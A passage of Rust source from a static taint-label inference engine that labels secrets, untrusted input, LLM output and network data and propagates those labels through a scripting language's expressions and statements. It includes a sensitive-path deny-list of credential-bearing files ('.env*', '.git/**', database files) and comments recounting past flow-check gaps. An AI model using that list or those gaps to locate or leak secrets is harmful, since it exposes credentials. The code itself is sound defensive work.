/// Source/sanitizer vocabulary — mirrors audit.rs `binding_taint`, keyed
/// the same way, projected via the ADR-0154 §5 table. `None` = not a
/// source (the caller falls back to argument propagation).
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
pub(crate) fn label_source(
    fn_name: &str,
    args: &[Expr],
    env: &BTreeMap<String, Label>,
) -> Option<Label> {
    // Static kind names only — the ADR-0154 §5 table covers them (pinned
    // by the exhaustiveness test in audit.rs); the fallback never fires.
    let kind_label = |kind: &str| legacy_taint_label(kind).unwrap_or_else(Label::bottom);
    match fn_name {
        // Secret sources. №544 step 1: the label is the ADR-0154 lattice
        // directly (conf=private, integrity=trusted) — the same projection
        // the type-layer source carries (semantic_types::secret_source_type
        // == Labeled(String, Private)); the "Secret" taint-kind
        // indirection is retired with the stage-2 migration.
        "env" | "secret" => Some(Label {
            user: Default::default(),
            conf: crate::labels::Conf::Private,
            integrity: crate::labels::Integrity::Trusted,
            consent: Default::default(),
        }),
        // LLM-output sources (model output is untrusted — ADR-0117).
        "call_llm" | "call_claude" | "call_llm_schema" | "reflex_generate" => {
            Some(kind_label("LlmOutput"))
        }
        // Untrusted-input sources (№268: MCP tool output reuses UserInput).
        // N2 (gh#1211): request_header — the same untrusted request lane.
        // N5 (gh#1215, ADR-0192): the html extraction family — scraped
        // content is untrusted input, same lane.
        "form_data" | "json_body" | "query_param" | "request_header" | "mcp_call"
        // №1035 (ZG-4, ADR-0227 §4): the inbound WebSocket frame text.
        | "ws_message"
        | "html_select" | "html_text" | "html_links" | "feed_parse" | "sitemap_parse"
        | "xml_parse" => Some(kind_label("UserInput")),
        // №1059 (ZG-2, issue #2207, ADR-0233): the metric READ seam —
        // process aggregates are PERIMETER data. The result carries the
        // reserved user word `internal`: conf stays Public (the number
        // itself is not confidential), but every public sink refuses the
        // word unless the program's №1032 row explicitly releases it —
        // the walk branch below (and the runtime twin) enforce exactly
        // that. The join semantics make the word CONTAGIOUS through
        // derived strings (`"attempts: " + seen.count` carries it too):
        // the documented release-free route is the derived-decision form
        // (`if seen.count > 5` decides internally, only the verdict
        // flows).
        "metric_get" | "metric_list" => Some(Label {
            user: [RESERVED_INTERNAL_LABEL.to_string()].into_iter().collect(),
            conf: crate::labels::Conf::Public,
            integrity: crate::labels::Integrity::Trusted,
            consent: Default::default(),
        }),
        // №325: network ingress and file ingress are untrusted sources —
        // the sink-clearance gate needs their labels to attribute
        // UNTRUSTED_EGRESS_* classes (ADR-0161 §3).
        // №455 layer 3: a file INGEST whose path is a LITERAL matching
        // the sensitive-path deny-list (`.env*`, `*.db`, `*.sqlite*`,
        // `.git/**`, `*.mlog`, `metalogos.toml`, `.mlog/**`) yields the
        // SECRET label (private conf), not the UserInput kind — the
        // stok-checks must treat allowlisted sensitive-file content as a
        // secret (the audit's finding: `Label::Internal` let a read
        // `.env` flow into outputs unchecked). Conservative superset of
        // the config-conditional wording: statically the label engine
        // cannot see `METALOGOS_SENSITIVE_PATH_ALLOWLIST`, so a
        // sensitive-named literal is marked Private unconditionally — the
        // runtime gate is the only way to actually read the file, and the
        // label matches the operator's explicit vouch. Non-literal paths
        // keep the source kinds below.
        // ── №1119 (issue #2330): the SEALED read — a file-ingest whose
        // LITERAL path is under the seal carries the reserved `sealed`
        // user word ON TOP of the base ingress verdict (the №455
        // sensitive literal keeps its Private floor; the word joins
        // over whichever base applies). The arm runs FIRST (before the
        // sensitive arm) so the word survives both base shapes. The
        // runtime twin is the `runtime_labels::source_return_label`
        // read arm — the ACTUAL value decides there (one rule, two
        // lanes; the literal forms are byte-identical). `read_file_or`
        // sits in the SAME arm — the №507 symmetry: the
        // explicit-silence twin labels exactly like the base read (the
        // naryad's RED-then-GREEN asymmetry pin).
        "read_file" | "read_file_tokens" | "read_file_or"
            if args
                .first()
                .map(|a| match a {
                    Expr::StringLit { value, .. } => crate::seal_set::seal_hit_raw(value),
                    _ => false,
                })
                .unwrap_or(false) =>
        {
            let sensitive = args
                .first()
                .map(|a| match a {
                    Expr::StringLit { value, .. } => {
                        crate::builtins::io::sensitive_path_match(value)
                    }
                    _ => false,
                })
                .unwrap_or(false);
            let mut label = if sensitive {
                Label {
                    user: Default::default(),
                    conf: crate::labels::Conf::Private,
                    integrity: crate::labels::Integrity::Trusted,
                    consent: Default::default(),
                }
            } else {
                kind_label("UserInput")
            };
            label.user.insert(RESERVED_SEALED_LABEL.to_string());
            Some(label)
        }
        "read_file" | "read_file_tokens"
            if args
                .first()
                .map(|a| match a {
                    Expr::StringLit { value, .. } => {
                        crate::builtins::io::sensitive_path_match(value)
                    }
                    _ => false,
                })
                .unwrap_or(false) =>
        {
            // №544 step 1: the lattice label directly (conf=private,
            // integrity=trusted) — the "Secret" taint row is retired.
            Some(Label {
                user: Default::default(),
                conf: crate::labels::Conf::Private,
                integrity: crate::labels::Integrity::Trusted,
                consent: Default::default(),
            })
        }
        "http_get" | "read_file" => Some(kind_label("UserInput")),
        // №1123 (issue #2335, ADR-0240 §2): the compiled handle embeds
        // the caller-provided candidate source — external data, the №325
        // ingress default (the runtime twin is the
        // `runtime_labels::source_return_label` row — one rule, two lanes).
        "pattern_compile" => Some(kind_label("UserInput")),
        // Sanitizers restore trust. №765 (gh#1418, Wave 59 — the audit
        // S-1b): render is REMOVED — a template with raw slots (`{{{ }}}`)
        // conducts the untrusted state verbatim (the let-form XSS); the
        // escape_html status is untouched (the audit's boundary).
        // A2 (naryad 781, the audit-23.10 S-1): escape_html restores the
        // INTEGRITY only — the CONFIDENTIALITY is the join of the
        // arguments (the N2/gh#1211 ct_eq form): an escaped secret is
        // still a secret. The HTML_INJECTION taint lane keeps its
        // Sanitized status (the №685/№695/№765 XSS contract is not
        // weakened — untrusted data stays cleaned for HTML output).
        "escape_html" => {
            let joined = args
                .iter()
                .fold(Label::bottom(), |acc, a| acc.join(&expr_label(a, env)));
            Some(Label {
                user: Default::default(),
                conf: joined.conf,
                integrity: crate::labels::Integrity::Trusted,
                consent: joined.consent,
            })
        }
        // N2 (gh#1211): ct_eq — the constant-time comparison verdict.
        // The INTEGRITY is restored (the verdict is the "validate before
        // decide" data the №327 decision gate asks for — comparing an
        // untrusted token against the expected secret IS the
        // validation). The CONFIDENTIALITY is the join of the arguments
        // (the 1-bit answer is still derived from the compared values —
        // a verdict over private material stays private for egress,
        // mirroring verify_password's Secret classification).
        "ct_eq" => {
            let joined = args
                .iter()
                .fold(Label::bottom(), |acc, a| acc.join(&expr_label(a, env)));
            Some(Label {
                user: Default::default(),
                conf: joined.conf,
                integrity: crate::labels::Integrity::Trusted,
                consent: joined.consent,
            })
        }
        // №274 (ADR-0136): redact masks secrets — the ONLY downward move
        // for `private` until №326 formalizes redact/declassify. Semantics:
        // mode "secrets"/"all" maps private → public/trusted; every other
        // label passes through UNCHANGED — quarantine (`poisoned`) is NOT
        // curable by redact (a channel is not a secret; ADR-0136 D2).
        "redact" => {
            let input = args
                .first()
                .map(|a| expr_label(a, env))
                .unwrap_or_else(Label::bottom);
            // №326: the policy is a VALUE — its target conf comes from
            // the registry (the single source of truth shared with the
            // runtime). Unknown/dynamic policies pass the input through
            // (conservative — no silent downward moves).
            let policy = args.get(1).and_then(|p| match p {
                Expr::StringLit { value, .. } => crate::builtins::string::redact_policy(value),
                _ => None,
            });
            let target_conf = policy.map(|pol| pol.target_conf);
            match (policy, target_conf) {
                // One-way: the data is destroyed — the result is a
                // compiler-derived value (bottom: public AND trusted).
                // Integrity is restored too (№327: the fingerprint
                // decisions are legal). QUARANTINE EXCEPTION: poisoned is
                // not curable by any policy (ADR-0154 §2.1 / §10) — the
                // channel is not the data.
                (_, Some("public")) => {
                    if input.conf == crate::labels::Conf::Poisoned {
                        Some(input)
                    } else {
                        Some(Label::bottom())
                    }
                }
                // №806 (B1): `hash_only` keeps the input CONFIDENTIALITY —
                // the unkeyed fingerprint of a low-entropy secret is
                // brute-forceable offline, so it must NOT declassify — but
                // still restores INTEGRITY: the full 256-bit digest is a
                // compiler-derived value for comparability (the №327
                // decision lift survives on non-secret data — the
                // error-code branching form). Public comparability of a
                // fingerprint is the keyed `hash_keyed` policy's job.
                (Some(pol), _) if pol.target_conf == "private" && pol.name == "hash_only" => {
                    if input.conf == crate::labels::Conf::Poisoned {
                        Some(input)
                    } else {
                        Some(Label {
                            integrity: crate::labels::Integrity::Trusted,
                            ..input
                        })
                    }
                }
                _ => Some(input),
            }
        }
        // №335 (spec §7.2 v2): consent_grant extends the value's
        // consent-scope set by the granted scope. Non-literal scope
        // cannot be named statically — conservative no-extension (the
        // redact dynamic-policy posture); the ledger still records the
        // runtime grant.
        "consent_grant" => {
            let input = args
                .first()
                .map(|a| expr_label(a, env))
                .unwrap_or_else(Label::bottom);
            match args.get(1) {
                Some(Expr::StringLit { value, .. }) => {
                    let consent = input
                        .consent
                        .clone()
                        .meet(crate::labels::ConsentScope::from_scopes([value.as_str()]));
                    Some(Label {
                        user: Default::default(),
                        conf: input.conf,
                        integrity: input.integrity,
                        consent,
                    })
                }
                _ => Some(input),
            }
        }
        // №335: consent_revoke — the FLAT cascade entry point. The
        // revoked value (and every value derived from it) carries the
        // QUARANTINE label: poison is ABSORBING in the lattice
        // (ADR-0154 §2.1) — join with anything stays poisoned, so the
        // cascade is the lattice's own semantics, not a separate
        // analysis. Quarantine clears the consent scope too.
        "consent_revoke" => Some(Label {
            user: Default::default(),
            conf: crate::labels::Conf::Poisoned,
            integrity: crate::labels::Integrity::Untrusted,
            consent: Default::default(),
        }),
        // №599 (ADR-0182 §3.3 step 1): the Image media-input bridge —
        // the result label is the IMAGE argument's label: the image is
        // the DATA carrier, so its conf, integrity AND consent scope
        // ride into the description (the ADR's «private image in →
        // private description out» and the consent-scope-on-the-carrier
        // promise). The text parameters (prompt / lang / model)
        // contribute their conf and integrity conservatively — the
        // answer can mirror their content — but NOT their consent
        // scopes: a scope covers the data it was granted FOR, and the
        // description is the image's content, not the prompt's (the
        // prompt's own protection rides its conf axis). Without this
        // rule the generic argument join would start from `bottom` and
        // its intersection consent join would silently EMPTY the
        // handle's scope on every call — the consent ride the ADR
        // commits to would be dead on arrival (pinned by the
        // naryad-599 consent test; the string form's labels are
        // unchanged — its literals carry bottom anyway).
        "vision_understand" | "ocr_extract" => {
            let mut out = args
                .first()
                .map(|a| expr_label(a, env))
                .unwrap_or_else(Label::bottom);
            for a in args.iter().skip(1) {
                let l = expr_label(a, env);
                out.conf = out.conf.join(l.conf);
                out.integrity = out.integrity.join(l.integrity);
            }
            Some(out)
        }
        // №938 (ADR-0182 §3.3 step 2): the Audio media-input bridge — the
        // same carrier rationale as the №599 image arm above: `stt_
        // transcribe`'s result label is the AUDIO argument's label (the
        // audio is the DATA carrier, so its conf, integrity AND consent
        // scope ride into the transcript — «private audio in → private
        // transcript out»), while the text parameter (model) contributes
        // its conf and integrity conservatively but NOT its consent
        // scope. Pinned by the naryad-938 consent test; the string
        // form's labels are unchanged — its literals carry bottom anyway.
        "stt_transcribe" => {
            let mut out = args
                .first()
                .map(|a| expr_label(a, env))
                .unwrap_or_else(Label::bottom);
            for a in args.iter().skip(1) {
                let l = expr_label(a, env);
                out.conf = out.conf.join(l.conf);
                out.integrity = out.integrity.join(l.integrity);
            }
            Some(out)
        }
        // `omni_ask` (№938): the carrier is the OPTIONAL media argument
        // (the second one, §3.3.2) — the rule engages only when it is
        // present; the 1-argument text form keeps the generic join (no
        // rule). The prompt/model text parameters contribute their conf
        // and integrity conservatively, NOT their consent scopes.
        "omni_ask" if args.len() >= 2 => {
            let mut out = expr_label(&args[1], env);
            for (i, a) in args.iter().enumerate() {
                if i == 1 {
                    continue;
                }
                let l = expr_label(a, env);
                out.conf = out.conf.join(l.conf);
                out.integrity = out.integrity.join(l.integrity);
            }
            Some(out)
        }
        // №939 (ADR-0182 §3.3 step 3) + №945 (ADR-0182 §7.3): the video
        // media-input bridge — the same carrier rationale as the
        // №599/№938 arms above: `video_understand`'s result label is the
        // SEGMENT argument's label (the handle is the DATA carrier, so
        // its conf, integrity AND consent scope ride into the description
        // — «private segment in → private description out»; the arm is
        // form-agnostic — the VideoFrame (№939) and VideoSegment (№945)
        // handle twins ride the same rule), while the text parameters
        // (prompt / model) contribute their conf and integrity
        // conservatively but NOT their consent scopes. Pinned by the
        // naryad-939/naryad-945 consent tests; the string form's labels
        // are unchanged — its literals carry bottom anyway. The name
        // only occurs under the `video` feature (the builtin's own
        // gate); the static rule is unconditional for simplicity.
        "video_understand" => {
            let mut out = args
                .first()
                .map(|a| expr_label(a, env))
                .unwrap_or_else(Label::bottom);
            for a in args.iter().skip(1) {
                let l = expr_label(a, env);
                out.conf = out.conf.join(l.conf);
                out.integrity = out.integrity.join(l.integrity);
            }
            Some(out)
        }
        // ── №951: THE REGISTRY'S OWN SOURCES, not only the named ones.
        //
        // The arms above are a HAND-WRITTEN vocabulary of 25 names. The
        // registry classifies 153 builtins as `Role::Source`, so 128
        // sources entered the lattice as BOTTOM — public and trusted.
        // Verified on the published binary: `print(env_or("SP", "d"))`,
        // `print(generate_key(32))`, `print(web_search("q"))` and
        // `print(http_download(url, f))` all passed `mlog check`.
        //
        // Two of the registry's channel classes answer for themselves and
        // are derived here instead of being named by hand:
        //
        //   `Label::Secret`  — the channel carries a secret → private,
        //                      trusted (env_or, generate_key, world_state);
        //   `Label::Network` — the channel comes from the network, so the
        //                      ANSWER is remote data → public, untrusted
        //                      (web_search, http_download, imap_read,
        //                      cal_read, card_read, geo_ip, weather,
        //                      whisper_transcribe, mcp_call, series_pull…).
        //
        // The class `Internal` is NOT derived here, and that is a decision
        // with a reason: `default_label` is the CHANNEL class of №316, not
        // a lattice label, and `Internal` conflates «own store» (`recall`,
        // `kv_get`, `query`) with «untrusted request body» (`json_body`
        // itself is classified `Internal` and is named by hand above as
        // untrusted). 94 names and 295 corpus uses hang on that
        // distinction, so it goes to the owner name by name (the owner
        // decision 13.11, variant 1) rather than being guessed here.
        // `Public` stays bottom, which is already correct.
        // `world_state` is excluded from the derivation below, and the
        // reason is a DESIGN CHOICE of the project, not an oversight: its
        // refusal is owned by the RUNTIME layer (№355/№691, ADR-0159 — the
        // conformance fixture `sst_001_world_state_materialization_refused`
        // says so in its first line: «the materialization surfaces refuse
        // the typed WORLD_STATE_PRIVATE refusal at RUNTIME on BOTH
        // backends»). Deriving a STATIC refusal here would pre-empt that
        // runtime refusal and break the two examples the project uses to
        // demonstrate it (`w10_embodied_sim`, `w11_embodied_bounds`, pinned
        // by `tests/naryad_436_embodied_examples.rs` as executing cleanly).
        // Whether the static gate should ALSO refuse it — fail earlier — is
        // put to the owner rather than decided here.
        "world_state" => None,
        other => {
            let derived = match classify(other).map(|c| (c.role, c.default_label)) {
                Some((
                    crate::builtins_classification::Role::Source,
                    crate::builtins_classification::Label::Secret,
                )) => Some(Label {
                    user: Default::default(),
                    conf: crate::labels::Conf::Private,
                    integrity: crate::labels::Integrity::Trusted,
                    consent: Default::default(),
                }),
                Some((
                    crate::builtins_classification::Role::Source,
                    crate::builtins_classification::Label::Network,
                )) => Some(Label {
                    user: Default::default(),
                    conf: crate::labels::Conf::Public,
                    integrity: crate::labels::Integrity::Untrusted,
                    consent: Default::default(),
                }),
                _ => None,
            };
            // The №689 PRIVATE-FIELD rule WINS where it applies, and the
            // derivation must not shadow it.
            //
            // `expr_label` consults `label_source` FIRST and
            // `registry_private_flow_label` only if it returned `None`, so
            // returning the derived class alone SHADOWED №689: `imap_read`
            // carries private FIELDS through its `field_meta`, and the
            // derivation's `public, untrusted` silently replaced that
            // rule's `private, trusted` — a WEAKENING on the
            // confidentiality axis. The full suite caught it (the four
            // `n689_imap_read_*` tests); the corpus sweep could not,
            // because a sweep counts findings and a label getting weaker
            // changes no count until something stops refusing.
            //
            // Where both would answer, the private-field rule stands alone
            // rather than being joined with the network class, and that is
            // a judgment with a reason: `private` already refuses at every
            // sink the integrity axis would have caught (`exec`, an output
            // sink, a network sink — the confidentiality clearance fires
            // first), so joining `untrusted` onto it buys no refusal that
            // is not already there, while it DOES change the diagnostic
            // class the project pinned (`sink_check_id` names the integrity
            // class ahead of the confidentiality one, so `PII_EGRESS_*`
            // would become `UNTRUSTED_EGRESS_*` for every mail read).
            // Trading a pinned, more informative class for a refusal that
            // already exists is not a gain.
            match registry_private_flow_label(other) {
                Some(p) => Some(p),
                None => derived,
            }
        }
    }
}

/// Label of an expression under environment `env`. Join is componentwise;
/// literals and unknown identifiers are `bottom` (ADR-0154 Appendix A:
/// unannotated params and unresolved names start open — the sink-gate
/// №325 reads these labels, it does not trust them).
fn expr_label(expr: &Expr, env: &BTreeMap<String, Label>) -> Label {
    match expr {
        Expr::StringLit { .. } | Expr::FloatLit { .. } | Expr::BoolLit { .. } => Label::bottom(),
        // №332 (ADR-0164): HandleSource/ProvBind labels are resolved at
        // the LetBinding/Assign insertion points (origin declarations are
        // not in scope here). Legal constructions only appear there —
        // this arm is the conservative fallback (bottom) for the general
        // walker; the origin pass refuses illegal positions loudly.
        Expr::HandleSource { .. } => Label::bottom(),
        Expr::ProvBind { inner, .. } => expr_label(inner, env),
        Expr::Ident { name, .. } => env.get(name).cloned().unwrap_or_else(Label::bottom),
        Expr::FieldAccess { object, .. } => expr_label(object, env),
        Expr::FnCall { name, args, .. } => {
            // №765 (gh#1418, Wave 59 — the audit S-1b): render is NOT a
            // blanket sanitizer — the seeded raw map decides per position
            // (the №685 walk mirror): the all-escaped template keeps the
            // sanitizer semantics (the №685-D/n98 pins — the escaped slot
            // escapes at runtime), any raw slot conducts the join of its
            // raw args (the let-form XSS the audit pinned), and a
            // dynamic/unknown name is the conservative join of ALL value
            // args (the №685-E fail-closed pin). The BINARY predicate
            // lists took the blanket removal; the ENGINES carry the
            // position-aware form — the only shape that satisfies both
            // the audit's fix and the №685 interlocks.
            if name == "render" {
                let snapshot = crate::html_label::render_raw_snapshot();
                let raw_positions =
                    crate::html_label::resolve_raw_positions(&snapshot, args.first());
                let is_raw = |idx: usize| raw_positions.map(|p| p.contains(&idx)).unwrap_or(true);
                // A2 (naryad 781, the audit-23.10 S-1): an ESCAPED slot
                // restores the INTEGRITY only — its CONFIDENTIALITY is the
                // argument's (the ct_eq form); a raw slot conducts
                // EVERYTHING (№765 unchanged); an unknown/dynamic template
                // name stays the conservative conductor (fail-closed).
                let mut acc = Label::bottom();
                for (idx, a) in args.iter().skip(1).enumerate() {
                    let l = expr_label(a, env);
                    if is_raw(idx) {
                        acc = acc.join(&l);
                    } else {
                        acc = acc.join(&Label {
                            user: Default::default(),
                            conf: l.conf,
                            integrity: crate::labels::Integrity::Trusted,
                            consent: l.consent,
                        });
                    }
                }
                return acc;
            }
            // №1033 (а): the crypto round-trip verbatim rule — the more
            // specific fact wins over the generic join (the same order
            // the №982 store lookup uses). encrypt/decrypt are not in
            // label_source; the arm is reached on every call and the
            // helper answers only for the two names.
            if let Some(first) = args.first() {
                if let Some(l) =
                    crate::runtime_labels::crypto_roundtrip_label(name, &expr_label(first, env))
                {
                    return l;
                }
            }
            if let Some(l) = label_source(name, args, env) {
                return l;
            }
            // №689: the registry private-field bridge — the field marks
            // of a Struct-typed return reach the flow layer (the mail
            // ПДн egress speaks: the PII_EGRESS_* classes on
            // smtp_send/http_post/respond, the RED-first proof in
            // tests/naryad_689_private_field_flow.rs). After label_source
            // (the sanitizers keep precedence — redact cures), before the
            // argument join (the bottom fallback was the R-1 silence).
            if let Some(l) = registry_private_flow_label(name) {
                return l;
            }
            // №1034 (ADR-0225 §rows): the pg row lane — db_private + the
            // schema-joined user labels on the pg_query/pg_query_one
            // results. After the №689 registry bridge (the sanitizers
            // keep precedence), before the receipt arm.
            if let Some(l) = pg_row_flow_label(name) {
                return l;
            }
            // ── №980: a RECEIPT that ECHOES one caller argument — the
            // return carries THAT argument's label, not bottom and not
            // the payload join (`sink_receipt::RECEIPT_ECHO_ARGS`, one
            // table, every lane, the same order). Before the receipt
            // arm: the wrapper is machinery, the interpolated reason
            // rides its own label. A missing argument (the 1-arg
            // quarantine_write) falls through to the pure receipt.
            if let Some(i) = crate::sink_receipt::receipt_echo_arg(name) {
                if let Some(a) = args.get(i) {
                    return expr_label(a, env);
                }
            }
            // ── №964: a SINK's value is a RECEIPT, not the payload.
            // After the private-field bridge (a typed struct return
            // declares its own field labels and those win) and before the
            // argument join (which is what poisoned the receipt).
            if crate::sink_receipt::is_sink_receipt(name) {
                return Label::bottom();
            }
            // ── №978: a SINK's value that carries EXTERNAL data — the
            // remote response body, the host stdout, a human's answer —
            // arrives `public, untrusted`, not as the argument join (the
            // №316 asymmetry: `http_get → respond` refused while
            // `http_post → respond` passed the same remote body through
            // as trusted). After the receipt arm, before the join; the
            // table and the reasons live with the classification
            // (`sink_receipt::external_sink_return`), read by ALL FOUR
            // lanes since №981 (issue #1995) — before it, the VM and TW
            // runtime arms stood without the rule and the executor
            // executed what `mlog check` refuses.
            if crate::sink_receipt::external_sink_return(name) {
                return Label {
                    user: Default::default(),
                    conf: crate::labels::Conf::Public,
                    integrity: crate::labels::Integrity::Untrusted,
                    consent: Default::default(),
                };
            }
            // Data flows through ordinary functions: join of the arguments.
            let mut acc = Label::bottom();
            for a in args {
                acc = acc.join(&expr_label(a, env));
            }
            // ── №950 hook (а) (ADR-0154 §12.2): the CALLED BODY's own
            // sources. Before this the arm stopped at the argument join —
            // a source evaluated INSIDE the callee was invisible at the
            // call site (the audit's pin B1: `Fetch()` calling `env()`,
            // then `http_post(Fetch())`, `mlog check` clean). Joining the
            // callee's `return_internal` is MONOTONE — the result can only
            // rise in the lattice — so no program that passed the gate for
            // a legitimate reason starts failing, and every program that
            // failed still fails. Unseeded snapshot (`None`) = the exact
            // pre-№950 behaviour: the fix is opt-in per entry point, never
            // a silent change under an entry point that did not seed.
            if let Some(summary) = interproc_summary_of(name) {
                acc = acc.join(&summary.return_internal);
            }
            acc
        }
        // Qualified calls: a TOOL METHOD summarizes exactly like a pattern
        // (№950 — a ToolMethod is structurally a PatternDecl), so the
        // callee's internal sources ride its return label the same way;
        // a name with no summary (a module function at this slice) keeps
        // the argument-propagation boundary.
        Expr::QualifiedCall {
            module,
            function,
            args,
            ..
        } => {
            let mut acc = Label::bottom();
            for a in args {
                acc = acc.join(&expr_label(a, env));
            }
            if let Some(summary) = interproc_summary_of(&format!("{module}.{function}")) {
                acc = acc.join(&summary.return_internal);
            }
            acc
        }
        Expr::BinaryOp { left, right, .. } => expr_label(left, env).join(&expr_label(right, env)),
        // Conditions do not taint values; branches do.
        Expr::IfElse {
            then_branch,
            else_branch,
            ..
        } => expr_label(then_branch, env).join(&expr_label(else_branch, env)),
        Expr::List { items, .. } => {
            let mut acc = Label::bottom();
            for item in items {
                acc = acc.join(&expr_label(item, env));
            }
            acc
        }
        // `list[index]` yields an ELEMENT of the object; the list label is
        // already the join of its elements, so the object label is the
        // sound answer (the index selects, it does not contribute).
        Expr::IndexAccess { object, .. } => expr_label(object, env),
        Expr::StructLit { fields, .. } => {
            let mut acc = Label::bottom();
            for v in fields.values() {
                acc = acc.join(&expr_label(v, env));
            }
            acc
        }
        // Block-expression branches: join of every expression label that
        // appears in the branch bodies (approximation of the block's value
        // — recorded in Appendix A).
        Expr::BlockIfElse {
            then_body,
            else_ifs,
            else_body,
            ..
        } => {
            let mut acc = block_expr_label(then_body, env);
            for (_, body) in else_ifs {
                acc = acc.join(&block_expr_label(body, env));
            }
            if let Some(body) = else_body {
                acc = acc.join(&block_expr_label(body, env));
            }
            acc
        }
        // №369: match-as-expression — the value carries the join of the
        // scrutinee's label (control dependence, REFERENCE §labels: the
        // scrutinee's label joins every variable assigned in any arm) with
        // every arm body's expression labels; else body joins too.
        Expr::MatchExpr {
            scrutinee,
            arms,
            else_body,
            ..
        } => {
            let mut acc = expr_label(scrutinee, env);
            for arm in arms {
                acc = acc.join(&block_expr_label(arm.body(), env));
            }
            if let Some(eb) = else_body {
                acc = acc.join(&block_expr_label(eb, env));
            }
            acc
        }
        // `try expr` returns the value or Unit on error — the value label
        // is an upper bound, keep the inner label.
        Expr::Try { expr, .. } => expr_label(expr, env),
    }
}

/// Join of every expression label appearing (top-level-ish) in a block —
/// used for block-expression value approximation only.
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn block_expr_label(stmts: &[Statement], env: &BTreeMap<String, Label>) -> Label {
    let mut acc = Label::bottom();
    for st in stmts {
        match st {
            Statement::LetBinding { value, .. } | Statement::Assign { value, .. } => {
                acc = acc.join(&expr_label(value, env));
            }
            Statement::Return { value, .. } | Statement::ExprStmt { expr: value, .. } => {
                acc = acc.join(&expr_label(value, env));
            }
            Statement::IfThen { body, .. } => {
                acc = acc.join(&block_expr_label(body, env));
            }
            Statement::IfElseBlock {
                then_body,
                else_ifs,
                else_body,
                ..
            } => {
                acc = acc.join(&block_expr_label(then_body, env));
                for (_, body) in else_ifs {
                    acc = acc.join(&block_expr_label(body, env));
                }
                if let Some(body) = else_body {
                    acc = acc.join(&block_expr_label(body, env));
                }
            }
            _ => {}
        }
    }
    acc
}

/// Merge rule shared by all merge points: per-variable componentwise join
/// of the entry environment and every branch environment (a branch that
/// did not assign the variable contributes the entry label — this is what
/// makes one-sided assignment conservative).
fn merge_envs(
    entry: &BTreeMap<String, Label>,
    branches: &[&BTreeMap<String, Label>],
) -> BTreeMap<String, Label> {
    let mut names: Vec<&String> = entry.keys().collect();
    for b in branches {
        names.extend(b.keys());
    }
    let mut out = BTreeMap::new();
    for name in names {
        let mut acc = entry.get(name).cloned().unwrap_or_else(Label::bottom);
        for b in branches {
            acc = acc.join(&b.get(name).cloned().unwrap_or_else(Label::bottom));
        }
        out.insert(name.clone(), acc);
    }
    out
}

/// Structurally collect every variable ASSIGNED or LET-BOUND in a
/// statement sequence (recursively through nested blocks) — used by the
/// Match scrutinee rule, which must trigger on assignment SHAPE, not on
/// label changes (a branch can assign the same label it inherited).
#[allow(clippy::wildcard_enum_match_arm)] // №532 tail: report/parse-only catch-all, no security decision reads this arm (docs/wildcard-tail-ledger.md)
fn collect_assigned_vars(stmts: &[Statement], out: &mut std::collections::HashSet<String>) {
    for st in stmts {
        match st {
            Statement::LetBinding { name, .. } | Statement::Assign { name, .. } => {
                out.insert(name.clone());
            }
            Statement::Each { variable, body, .. } => {
                out.insert(variable.clone());
                collect_assigned_vars(body, out);
            }
            Statement::EachWithIndex {
                index_var,
                item_var,
                body,
                ..
            } => {
                out.insert(index_var.clone());
                out.insert(item_var.clone());
                collect_assigned_vars(body, out);
            }
            Statement::While { body, .. } => collect_assigned_vars(body, out),
            Statement::IfThen { body, .. } => collect_assigned_vars(body, out),
            Statement::IfElseBlock {
                then_body,
                else_ifs,
                else_body,
                ..
            } => {
                collect_assigned_vars(then_body, out);
                for (_, body) in else_ifs {
                    collect_assigned_vars(body, out);
                }
                if let Some(body) = else_body {
                    collect_assigned_vars(body, out);
                }
            }
            Statement::Match {
                arms, else_body, ..
            } => {
                for arm in arms {
                    let body = match arm {
                        MatchArm::Exact(_, b)
                        | MatchArm::StartsWith(_, b)
                        | MatchArm::Contains(_, b)
                        | MatchArm::Compare(_, _, b) => b,
                    };
                    collect_assigned_vars(body, out);
                }
                if let Some(body) = else_body {
                    collect_assigned_vars(body, out);
                }
            }
            _ => {}
        }
    }
}

/// Infer one statement sequence, mutating `env`; value-producing
/// statements (Return, ExprStmt) join the pattern `output`.
fn infer_block(stmts: &[Statement], env: &mut BTreeMap<String, Label>, output: &mut Label) {
    for st in stmts {
        infer_stmt(st, env, output);
    }
}

fn infer_stmt(st: &Statement, env: &mut BTreeMap<String, Label>, output: &mut Label) {
    match st {
        // LetBinding/Assign — the label comes from the RHS (Assign replaces:
        // reassignment to a safe value lowers the label in straight-line
        // code, mirroring the TaintTracker untaint semantics; merge points
        // re-add the conservatism).
        Statement::LetBinding {
            name,
            value,
            label_ann,
            ..
        } => {
            let mut l = expr_label(value, env);
            // №1027 (M1-6b): the annotation JOINS with the actual flow
            // label — the stricter side wins (the label-machine join).
            // The WEAKENING annotation refuses loudly in
            // `check_let_annotation_labels` (the check walk); here the
            // join stays conservative for every reachable path.
            if let Some(ann) = label_ann {
                if let Ok(declared) = parse_label_ann(&ann.raw) {
                    l = l.join(&declared);
                }
            }
            env.insert(name.clone(), l);
        }
        Statement::Assign { name, value, .. } => {
            let l = expr_label(value, env);
            env.insert(name.clone(), l);
        }
        // Each: the iterator takes the ITERABLE's label; the body cannot
        // raise it (restored after the body). Loop exit: join of the entry
        // and post-body environments for every other variable.
        Statement::Each {
            variable,
            iterable,
            body,
            ..
        } => {
            let it_label = expr_label(iterable, env);
            env.insert(variable.clone(), it_label.clone());
            let entry = env.clone();
            infer_block(body, env, output);
            env.insert(variable.clone(), it_label);
            *env = merge_envs(&entry, &[&*env]);
        }
        Statement::EachWithIndex {
            index_var,
            item_var,
            iterable,
            body,
            ..
        } => {
            let it_label = expr_label(iterable, env);
            env.insert(item_var.clone(), it_label.clone());
            // The index is a position, not data: bottom (Appendix A).
            env.insert(index_var.clone(), Label::bottom());
            let entry = env.clone();
            infer_block(body, env, output);
            env.insert(item_var.clone(), it_label);
            env.insert(index_var.clone(), Label::bottom());
            *env = merge_envs(&entry, &[&*env]);
        }
        // While — bounded fixpoint: the body runs until the environment
        // stabilizes (≤ 8 passes). Monotone joins on a finite lattice make
        // this the exact fixpoint; the cap is a termination guard.
        // Condition labels are ignored (conditions do not taint values).
        Statement::While { body, .. } => {
            for _ in 0..LABEL_FIXPOINT_MAX_PASSES {
                let before = env.clone();
                infer_block(body, env, output);
                // join so loop-carried growth accumulates across passes
                for (k, v) in env.iter_mut() {
